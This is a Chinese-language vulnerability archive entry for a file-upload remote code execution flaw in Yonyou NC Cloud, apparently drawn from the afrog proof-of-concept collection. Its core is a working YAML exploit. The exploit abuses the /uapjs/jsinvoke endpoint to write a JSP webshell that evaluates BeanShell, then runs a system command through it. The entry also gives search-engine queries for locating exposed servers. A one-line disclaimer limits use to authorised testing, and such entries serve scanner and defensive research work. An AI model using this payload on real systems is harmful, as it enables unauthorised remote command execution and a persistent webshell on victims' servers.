---
title: 'yonyou-nccloud-uapjs-upload-rce: 用友 NC Cloud 文件上传'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: yonyou-nccloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nccloud-uapjs-upload-rce.yaml
biupoc_url: https://poc.biu.life/ti/f_wakoYSfCbMcxNaU73FdO-Iyfq1pDpjHtxCaBtlLfEhLdaRgV7gKsN9WB-q-9-FjL2CFjQR3miJ1Z2GXPfW67VOXrmfr_cSVpw8Kw3OPvhBTZ_e
references:
- https://www.cnblogs.com/pursue-security/p/17685176.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-NC-Cloud-jsinvoke-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/647100945
- https://stack.chaitin.com/vuldb/detail/a4b6d075-63f4-4e5b-a439-94642f54263a
- https://www.cnblogs.com/pa0fu/p/18269408
- https://github.com/fliggyaa/fscanpoc
- https://www.zbysec.com/?mod=news_detail&id=112
- https://stack.chaitin.com/poc/detail/4395
- https://zhuanlan.zhihu.com/p/2004168087210063567
- https://qkl.seebug.org/vuldb/ssvid-99729
---

# yonyou-nccloud-uapjs-upload-rce: 用友 NC Cloud 文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/f_wakoYSfCbMcxNaU73FdO-Iyfq1pDpjHtxCaBtlLfEhLdaRgV7gKsN9WB-q-9-FjL2CFjQR3miJ1Z2GXPfW67VOXrmfr_cSVpw8Kw3OPvhBTZ_e) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou-nccloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: app="用友-NC-Cloud"ZoomEye: app:"Yonyou NC Cloud"Hunter: web.body="uap/rbac"

## PoC

```yaml
id: yonyou-nccloud-uapjs-upload-rce

info:
  name: 用友 NC Cloud 文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    FOFA: app="用友-NC-Cloud"
    ZoomEye: app:"Yonyou NC Cloud"
    Hunter: web.body="uap/rbac"
  reference:
    - https://mp.weixin.qq.com/s/AdbzqcXkZ4GoQUI3J6Qeyw
  tags: yonyou,nccloud,upload,rce
  created: 2023/07/20

set:
  randstr: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /uapjs/jsinvoke/?action=invoke
      body: |
        {"serviceName":"nc.itf.iufo.IBaseSPService","methodName":"saveXStreamConfig","parameterTypes":["java.lang.Object","java.lang.String"],"parameters":["${param.getClass().forName(param.error).newInstance().eval(param.cmd)}","webapps/nc_web/{{randstr}}.jsp"]}
    expression: response.status == 200
  r1:
    request:
      method: POST
      path: /{{randstr}}.jsp?error=bsh.Interpreter
      body: |
        cmd=org.apache.commons.io.IOUtils.toString(Runtime.getRuntime().exec("ipconfig").getInputStream())
    expression: response.status == 200 && response.body.bcontains(b'Windows IP')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-nccloud-uapjs-upload-rce-用友-nc-cloud-文件上传.yaml`](../../pocs/2025/2025_yonyou-nccloud-uapjs-upload-rce-用友-nc-cloud-文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nccloud-uapjs-upload-rce.yaml
- https://www.cnblogs.com/pursue-security/p/17685176.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-NC-Cloud-jsinvoke-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/647100945
- https://stack.chaitin.com/vuldb/detail/a4b6d075-63f4-4e5b-a439-94642f54263a
- https://www.cnblogs.com/pa0fu/p/18269408
- https://github.com/fliggyaa/fscanpoc
- https://www.zbysec.com/?mod=news_detail&id=112
- https://stack.chaitin.com/poc/detail/4395
- https://zhuanlan.zhihu.com/p/2004168087210063567
- https://qkl.seebug.org/vuldb/ssvid-99729
